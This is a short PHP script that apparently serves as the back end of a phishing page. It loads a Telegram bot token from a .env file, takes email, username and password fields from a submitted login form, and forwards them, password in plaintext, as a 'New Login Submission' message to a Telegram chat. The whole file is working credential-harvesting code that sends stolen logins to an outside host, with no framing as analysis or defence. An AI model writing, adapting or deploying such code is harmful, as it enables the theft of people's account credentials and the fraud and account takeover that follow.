<?php
// --- Manual .env loader (no Composer needed) ---
function loadEnv($path) {
    if (!file_exists($path)) return;
    $lines = file($path, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
    foreach ($lines as $line) {
        if (strpos($line, '=') !== false && strpos(trim($line), '#') !== 0) {
            list($key, $value) = explode('=', $line, 2);
            $key = trim($key);
            $value = trim($value);
            putenv(sprintf('%s=%s', $key, $value));
            $_ENV[$key] = $value;
            $_SERVER[$key] = $value;
        }
    }
}
loadEnv(__DIR__ . '/.env');
// ---------------------------------------------

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $email = $_POST['email'] ?? '';
    $username = $_POST['username'] ?? '';
    $password = $_POST['password'] ?? '';

    // Get credentials from environment (NOT hardcoded)
    $telegramToken = getenv('TELEGRAM_BOT_TOKEN') ?: $_ENV['TELEGRAM_BOT_TOKEN'] ?? '';
    $telegramChatId = getenv('TELEGRAM_CHAT_ID') ?: $_ENV['TELEGRAM_CHAT_ID'] ?? '';

    if (empty($telegramToken) || empty($telegramChatId)) {
        echo json_encode(["status" => "error", "message" => "Telegram credentials missing."]);
        exit;
    }

    $message = "New Login Submission:\n";
    $message .= "--------------------\n";
    $message .= "Email: " . htmlspecialchars($email) . "\n";
    $message .= "Username/ID: " . htmlspecialchars($username) . "\n";
    $message .= "Password: " . htmlspecialchars($password) . "\n";

    $telegramApiUrl = "https://api.telegram.org/bot$telegramToken/sendMessage";

    $data = [
        'chat_id' => $telegramChatId,
        'text' => $message
    ];

    $options = [
        'http' => [
            'method' => 'POST',
            'header' => "Content-Type: application/x-www-form-urlencoded\r\n",
            'content' => http_build_query($data)
        ]
    ];

    $context = stream_context_create($options);
    $result = file_get_contents($telegramApiUrl, false, $context);

    if ($result !== false) {
        echo json_encode(["status" => "success", "message" => $result]);
    } else {
        echo json_encode(["status" => "error", "message" => "Unable to send message."]);
    }
} else {
    echo json_encode(["status" => "error", "message" => "Invalid request method."]);
}
?>